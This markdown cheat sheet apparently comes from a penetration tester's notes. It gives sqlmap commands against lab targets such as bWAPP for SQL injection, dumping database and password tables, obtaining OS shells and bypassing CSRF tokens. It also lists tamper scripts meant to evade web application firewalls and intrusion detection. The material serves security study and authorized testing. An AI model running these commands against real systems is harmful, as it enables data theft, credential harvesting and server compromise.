# Sqlmap

Sqlmap is an open-source software used to detect and exploit database vulnerabilities, automating the identification and exploitation of SQL injection flaws. It provides a terminal-based user interface for comprehensive penetration testing.

- [Project on GitHub](https://github.com/sqlmapproject/sqlmap)
- [Usage Wiki](https://github.com/sqlmapproject/sqlmap/wiki/Usage)

- Install Sqlmap using the package manager.

```bash
apt install sqlmap
```

## Notes

- **Risk Levels**
    - `--risk=1/2/3` increases the aggressiveness and danger of payloads.
    - Default `1` is least destructive, avoiding data changes.
    - `2` adds heavy, time-based SQLi payloads, which might slow or crash the database.
    - `3` introduces OR-based payloads, potentially updating data and causing problems—use only in safe environments.

- **Level Values**
    - `--level=1/2/3/4/5` governs the depth of checks and quantity/types of headers tested.
    - `1` only tests GET and POST parameters (default).
    - Higher values expand coverage—`2` adds cookie testing, `3` adds headers, up to `5` with host and more advanced checks.
    - Every increment increases test volume and scan time, with `5` performing the largest number of requests.

- **Proxy Usage**
    - Proxying sqlmap via options like `--proxy="http://127.0.0.1:8080"` lets you route traffic through tools like Burp Suite for deeper request/response inspection and logging during tests.

- **Random Agent**
    - Option `--random-agent` picks a random User-Agent header, making automated traffic less identifiable and helping bypass simple security measures and detection by the target application.

## Basic Usage

- Display help options.

```bash
sqlmap --help
```

- Test a URL for SQL injection.

```bash
sqlmap -u <URL>
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string.php?id=1
```

- Specify a vulnerable parameter.

```bash
sqlmap -u <URL> -p <PARAMETER>
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string.php?id=1 -p id
```

## Database Enumeration

- List all available databases.

```bash
sqlmap -u <URL> --dbs
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string.php?id=1 -p id --dbs
```

- List tables in a specific database.

```bash
sqlmap -u <URL> -D <DATABASE> --tables
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string2.php?id=1 -D sqli_db --tables
```

- List columns in a specific table.


```bash
sqlmap -u <URL> -D <DATABASE> -T <TABLE> --columns
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string2.php?id=1 -D sqli_db -T users --columns
```

- Dump specific columns' data.

```bash
sqlmap -u <URL> -D <DATABASE> -T <TABLE> -C <COLUMN1,COLUMN2> --dump
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string2.php?id=1 -D sqli_db -T users -C id,name,email,password,enable --dump
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string2.php?id=1 -D sqli_db -T users --dump
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string2.php?id=1 -D sqli_db -T users -C id,name,email,password --dump
```

## Information Gathering

- Retrieve DBMS banner.

```bash
sqlmap -u <URL> -b
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string2.php?id=1 -b
```

- Get current DBMS user.

```bash
sqlmap -u <URL> --current-user
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string2.php?id=1 --current-user
```

- Get current database name.

```bash
sqlmap -u <URL> --current-db
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string2.php?id=1 --current-db
```

- Retrieve database server hostname.

```bash
sqlmap -u <URL> --hostname
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string2.php?id=1 --hostname
```

## User Enumeration

- Enumerate DBMS users.

```bash
sqlmap -u <URL> --users
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string2.php?id=1 --users
```

- Enumerate password hashes.

```bash
sqlmap -u <URL> --passwords
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string2.php?id=1 --passwords
```

- Enumerate user privileges.

```bash
sqlmap -u <URL> --privileges
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string2.php?id=1 --privileges
```

- Enumerate user roles.

```bash
sqlmap -u <URL> --roles
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string2.php?id=1 --roles
```

## Advanced Data Extraction

- Enumerate DBMS schema.

```bash
sqlmap -u <URL> --schema
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string2.php?id=1 --schema
```

- Count number of entries.

```bash
sqlmap -u <URL> --count
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string2.php?id=1 --count
```

- Dump all database entries.

```bash
sqlmap -u <URL> --dump-all
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string2.php?id=1 --dump-all
```

- Execute custom SQL query.

```bash
sqlmap -u <URL> --sql-query="show tables"
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string2.php?id=1 --sql-query="show tables"
```

## Shell Access

- Get interactive SQL shell.

```bash
sqlmap -u <URL> --sql-shell
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string.php?id=1 --sql-shell
```

```sql
select * from users;
```

- Get OS shell on target server.

```bash
sqlmap -u <URL> --os-shell
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string.php?id=1 --os-shell
```

- Automatic exploitation (get shell access).

```bash
sqlmap -u <URL> --os-pwn
```

```bash
sqlmap -u http://192.0.2.31/web-pentest/error-based-string.php?id=1 --os-pwn
```

## Sqlmap Directory And Maintenance

- Sqlmap saves data output at:

```basg
cd /root/.local/share/sqlmap/output
```

- Purge the Sqlmap data directory.

```bash
sqlmap --purge
```

- Update Sqlmap to the latest version.

```bash
sqlmap --update
```


## Cookie And Session Handling

- Use cookies for authenticated session.

```bash
sqlmap --cookie="PHPSESSID=abcd; security=low" -u <URL>
```

```bash
sqlmap --cookie="security_level=0; PHPSESSID=40ccf35dd00767683e87f69f529a5053" -u "http://192.0.2.239/bWAPP/sqli_1.php?title=a&action=search"
```

```bash
sqlmap --cookie="security_level=0; PHPSESSID=40ccf35dd00767683e87f69f529a5053" -u "http://192.0.2.239/bWAPP/sqli_1.php?title=a&action=search" --dbs
```

## Post Request Attacks

```bash
vim saved_request.txt
```

```bash
POST /bWAPP/sqli_13.php HTTP/1.1
Host: 192.0.2.239
Content-Length: 17
Cache-Control: max-age=0
Accept-Language: en-GB,en;q=0.9
Origin: http://192.0.2.239
Content-Type: application/x-www-form-urlencoded
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://192.0.2.239/bWAPP/sqli_13.php
Accept-Encoding: gzip, deflate, br
Cookie: security_level=0; PHPSESSID=40ccf35dd00767683e87f69f529a5053
Connection: keep-alive

movie=4&action=go
```

> Workflow
> 1. Configure Burp Suite proxy.
> 2. Capture and save the POST request using **Save Item** option.
> 3. Use the saved file with Sqlmap.

- Use captured POST/GET requests from Burp.

```bash
sqlmap -r <saved_request.txt>
```

```bash
sqlmap -r sqli-post
```

- Target specific parameter inside request.

```bash
sqlmap -r <saved_request.txt> -p <PARAMETER>
```

```bash
sqlmap -r sqli-post -p title
```

- Enumerate databases from saved request.

```bash
sqlmap -r <saved_request.txt> -p <PARAMETER> --dbs
```

```bash
sqlmap -r sqli-post -p title --dbs
```

- Find tables.

```bash
sqlmap -r sqli-post -p title -D bWAPP --tables
```

- Get columns from users table.

```bash
sqlmap -r sqli-post -p title -D bWAPP -T users --columns
```

- Dump user data.

```bash
sqlmap -r sqli-post -p title -D bWAPP -T users -C id,login,email,password,secret,activated,admin --dump
```

```bash
sqlmap -r sqli-post -p title -D bWAPP -T users --dump
```

- Use a random User-Agent and proxy the request.

```bash
sqlmap -r <saved_request.txt> --random-agent --proxy=http://127.0.0.1:8080
```

- Using random user agent and proxy:

```bash
sqlmap -r sqli-post2 --random-agent --proxy=http://127.0.0.1:8080 --dbs
```

```bash
sqlmap -r sqli-post2 --random-agent --proxy=http://127.0.0.1:8080 -D bWAPP --tables
```

## CSRF Token Handling

- Bypass CSRF protection during testing.

```bash
sqlmap -r <request.txt> --csrf-url=<URL> --csrf-token=<TOKEN> --risk=3 --level=5 --dbms=mysql
```

```bash
sqlmap -r update-user.txt --csrf-url=http://armour.local/profile --csrf-token="acdt67gshfuiuasfsg" --risk=2 --level=5 --dbms=mysql --dbs
```

- Targeting specific parameters:

```bash
sqlmap -r update-user.txt --csrf-url=http://armour.local/profile --csrf-token="acdt67gshfuiuasfsg" -p 'city' --random-agent --current-db --risk=2 --level=5 --dbms=mysql --dbs
```

- Discovering tables:

```bash
sqlmap -r update-user.txt --csrf-url=http://armour.local/profile --csrf-token="acdt67gshfuiuasfsg" -p 'city' --random-agent --current-db --risk=3 --level=5 --dbms=mysql -D sqli_db --tables
```

- Fetching table columns:

```bash
sqlmap -r update-user.txt --csrf-url=http://armour.local/profile --csrf-token="acdt67gshfuiuasfsg" -p 'city' --random-agent --current-db --risk=3 --level=5 --dbms=mysql -D sqli_db -T users,user_info --columns
```

- High risk and threaded attacks through proxy:

```bash
sqlmap -r user-service.txt --risk=3 --level=5 --threads 10 --proxy=http://127.0.0.1:8080
```


## Sqlmap Tamper Scripts

Sqlmap tamper scripts are Python scripts used to modify SQL injection payloads before sending them to the target server. Their main purpose is to bypass Web Application Firewalls (WAFs), Intrusion Prevention Systems (IPS), and input filters that block or sanitize SQLi payloads. Tamper scripts transform the payload to evade detection while retaining its intended effect.

### Why Use Tamper Scripts?

- Some web applications block or sanitize typical SQL injection payloads.

- Tamper scripts help bypass these defenses by altering payload syntax.

- They allow exploitation of SQLi vulnerabilities that might otherwise remain hidden.

- Customized tamper scripts can be created for unique filtering environments.

### How Tamper Scripts Work

- They process each injection payload just before sqlmap sends it.
- Transformations include encoding, obfuscation, replacing spaces, comments, or special characters.
- Multiple tamper scripts can be combined in a single scan.

### Using Tamper Scripts in sqlmap

-  Scripts Folder

```bash
cd /usr/share/sqlmap/tamper/
```

- List all available tamper scripts:

```bash
sqlmap --list-tampers
```

- Use one or more tamper scripts by specifying the `--tamper` option:

```bash
sqlmap -u <URL> --random-agent --risk=3 --level=5 --threads 10 --tamper=space2comment,between
```

```bash
sqlmap -r <saved_request.txt> --random-agent --proxy=http://127.0.0.1:8080 --tamper=space2comment,between --risk=3 --level=5 --threads 10
```

### Sqlmap Tamper Scripts - List and Descriptions

- `0eunion.py` - Replaces an integer followed by UNION with an integer followed by e0UNION.
- `apostrophemask.py` - Replaces single quotes (') with their UTF-8 full-width equivalents (e.g. ' -> %EF%BC%87).
- `apostrophenullencode.py` - Replaces single quotes (') with an illegal double Unicode encoding (e.g. ' -> %00%27).
- `appendnullbyte.py` - Appends an (Access) NULL byte character (%00) at the end of payload.
- `base64encode.py` - Encodes the entire payload using Base64.
- `between.py` - Replaces the greater-than operator (>) with NOT BETWEEN 0 AND # and the equal sign (=) with BETWEEN # AND #.
- `binary.py` - Injects the keyword binary where applicable.
- `bluecoat.py` - Replaces the space following an SQL statement with a random valid blank character, then converts = to LIKE.
- `chardoubleencode.py` - Double URL-encodes each character in the payload (ignores already encoded ones) (e.g. SELECT -> %2553%2545%254C%2545%2543%2554).
- `charencode.py` - URL-encodes all characters in a given payload (not processing already encoded) (e.g. SELECT -> %53%45%4C%45%43%54).
- `charunicodeencode.py` - Unicode-URL-encodes all characters in a given payload (not processing already encoded) (e.g. SELECT -> %u0053%u0045%u004C%u0045%u0043%u0054).
- `charunicodeescape.py` - Unicode-escapes non-encoded characters in a given payload (not processing already encoded) (e.g. SELECT -> \u0053\u0045\u004C\u0045\u0043\u0054).
- `commalesslimit.py` - Replaces (MySQL) instances like 'LIMIT M, N' with 'LIMIT N OFFSET M' counterpart.
- `commalessmid.py` - Replaces (MySQL) instances like 'MID(A, B, C)' with 'MID(A FROM B FOR C)' counterpart.
- `commentbeforeparentheses.py` - Prepends (inline) comment before parentheses (e.g. ( -> /**/().
- `concat2concatws.py` - Replaces (MySQL) instances like 'CONCAT(A, B)' with 'CONCAT_WS(MID(CHAR(0), 0, 0), A, B)' counterpart.
- `decentities.py` - HTML encode in decimal (using code points) all characters (e.g. ' -> ').
- `dunion.py` - Replaces instances of UNION withDUNION.
- `equaltolike.py` - Replaces all occurrences of operator equal ('=') with 'LIKE' counterpart.
- `equaltorlike.py` - Replaces all occurrences of operator equal ('=') with 'RLIKE' counterpart.
- `escapequotes.py` - Slash escape single and double quotes (e.g. ' -> \').
- `greatest.py` - Replaces greater than operator ('>') with 'GREATEST' counterpart.
- `halfversionedmorekeywords.py` - Adds (MySQL) versioned comment before each keyword.
- `hex2char.py` - Replaces each (MySQL) 0x encoded string with equivalent CONCAT(CHAR(),...) counterpart.
- `hexentities.py` - HTML encode in hexadecimal (using code points) all characters (e.g. ' -> &#x31;).
- `htmlencode.py` - HTML encode (using code points) all non-alphanumeric characters (e.g. ' -> ').
- `if2case.py` - Replaces instances like 'IF(A, B, C)' with 'CASE WHEN (A) THEN (B) ELSE (C) END' counterpart.
- `ifnull2casewhenisnull.py` - Replaces instances like 'IFNULL(A, B)' with 'CASE WHEN ISNULL(A) THEN (B) ELSE (A) END' counterpart.
- `ifnull2ifisnull.py` - Replaces instances like 'IFNULL(A, B)' with 'IF(ISNULL(A), B, A)' counterpart.
- `informationschemacomment.py` - Add an inline comment (/**/) to the end of all occurrences of (MySQL) "information_schema" identifier.
- `least.py` - Replaces greater than operator ('>') with 'LEAST' counterpart.
- `lowercase.py` - Replaces each keyword character with lower case value (e.g. SELECT -> select).
- `luanginx.py` - LUA-Nginx WAFs Bypass (e.g. Cloudflare).
- `luanginxmore.py` - LUA-Nginx WAFs Bypass (e.g. Cloudflare) with 4.2 million parameters.
- `misunion.py` - Replaces instances of UNION with -.1UNION.
- `modsecurityversioned.py` - Embraces complete query with (MySQL) versioned comment.
- `modsecurityzeroversioned.py` - Embraces complete query with (MySQL) zero-versioned comment.
- `multiplespaces.py` - Adds multiple spaces (' ') around SQL keywords.
- `ord2ascii.py` - Replaces ORD() occurrences with equivalent ASCII() calls. Requirement: MySQL.  
  Example: `tamper("ORD('42')")` -> `"ASCII('42')"`
- `overlongutf8.py` - Converts all (non-alphanum) characters in a given payload to overlong UTF8 (not processing already encoded) (e.g. ' -> %C0%A7).
- `overlongutf8more.py` - Converts all characters in a given payload to overlong UTF8 (not processing already encoded) (e.g. SELECT -> %C1%93%C1%85%C1%8C%C1%85%C1%83%C1%94).
- `percentage.py` - Adds a percentage sign ('%') in front of each character (e.g. SELECT -> %S%E%L%E%C%T).
- `plus2concat.py` - Replaces plus operator ('+') with (MsSQL) function CONCAT() counterpart.
- `plus2fnconcat.py` - Replaces plus operator ('+') with (MsSQL) ODBC function {fn CONCAT()} counterpart.
- `randomcase.py` - Replaces each keyword character with random case value (e.g. SELECT -> SEleCt).
- `randomcomments.py` - Inserts random inline comments within SQL keywords (e.g. SELECT -> S/**/E/**/LECT).
- `schemasplit.py` - Splits FROM schema identifiers (e.g. 'testdb.users') with whitespace (e.g. 'testdb 9.e.users').
- `scientific.py` - Abuses MySQL scientific notation.
- `sleep2getlock.py` - Replaces instances like 'SLEEP(5)' with (e.g.) "GET_LOCK('ETgP',5)".
- `sp_password.py` - Appends (MsSQL) function 'sp_password' to the end of the payload for automatic obfuscation from DBMS logs.
- `space2comment.py` - Replaces space character (' ') with comments '/**/'.
- `space2dash.py` - Replaces space character (' ') with a dash comment ('--') followed by a random string and a new line ('\n').
- `space2hash.py` - Replaces (MySQL) instances of space character (' ') with a pound character ('#') followed by a random string and a new line ('\n').
- `space2morecomment.py` - Replaces (MySQL) instances of space character (' ') with comments '/**_**/'.
- `space2morehash.py` - Replaces (MySQL) instances of space character (' ') with a pound character ('#') followed by a random string and a new line ('\n').
- `space2mssqlblank.py` - Replaces (MsSQL) instances of space character (' ') with a random blank character from a valid set of alternate characters.
- `space2mssqlhash.py` - Replaces space character (' ') with a pound character ('#') followed by a new line ('\n').
- `space2mysqlblank.py` - Replaces (MySQL) instances of space character (' ') with a random blank character from a valid set of alternate characters.
- `space2mysqldash.py` - Replaces space character (' ') with a dash comment ('--') followed by a new line ('\n').
- `space2plus.py` - Replaces space character (' ') with plus ('+').
- `space2randomblank.py` - Replaces space character (' ') with a random blank character from a valid set of alternate characters.
- `substring2leftright.py` - Replaces PostgreSQL SUBSTRING with LEFT and RIGHT.
- `symboliclogical.py` - Replaces AND and OR logical operators with their symbolic counterparts (&& and ||).
- `unionalltounion.py` - Replaces instances of UNION ALL SELECT with UNION SELECT counterpart.
- `unmagicquotes.py` - Replaces quote character (') with a multi-byte combo %BF%27 together with generic comment at the end (to make it work).
- `uppercase.py` - Replaces each keyword character with upper case value (e.g. select -> SELECT).
- `varnish.py` - Appends a HTTP header 'X-originating-IP' to bypass Varnish Firewall.
- `versionedkeywords.py` - Encloses each non-function keyword with (MySQL) versioned comment.
- `versionedmorekeywords.py` - Encloses each keyword with (MySQL) versioned comment.
- `xforwardedfor.py` - Append a fake HTTP header 'X-Forwarded-For' (and alike).

### Best Practices

- Start testing without tamper scripts to identify vulnerable points.
- Use tamper scripts only when default payloads are blocked or sanitized.
- Combine multiple tamper scripts if needed.
- Test one script at a time to isolate effective payload alterations.
- Always verify the impact on target behavior to avoid false negatives.

### References

- Official Wiki: [Sqlmap Tamper Scripts](https://github.com/sqlmapproject/sqlmap/wiki/Usage#tamper-scripts)  
- Example scripts folder: `/usr/share/sqlmap/tamper/` or equivalent in your installation  
- Community tutorials and blog posts explaining tamper techniques.

## Related
- [[Ghauri]] — alternative automated tool
- [[SQL-Injection(SQLi)]] — vulnerability it exploits
- [[Blind-SQL-Injection]] — automates blind extraction
- [[Out-of-Band-SQL-Injection-(OOB-SQLi)]] — supported OOB mode
- [[SQL-Injection-Payload-List]] — related tooling/payloads
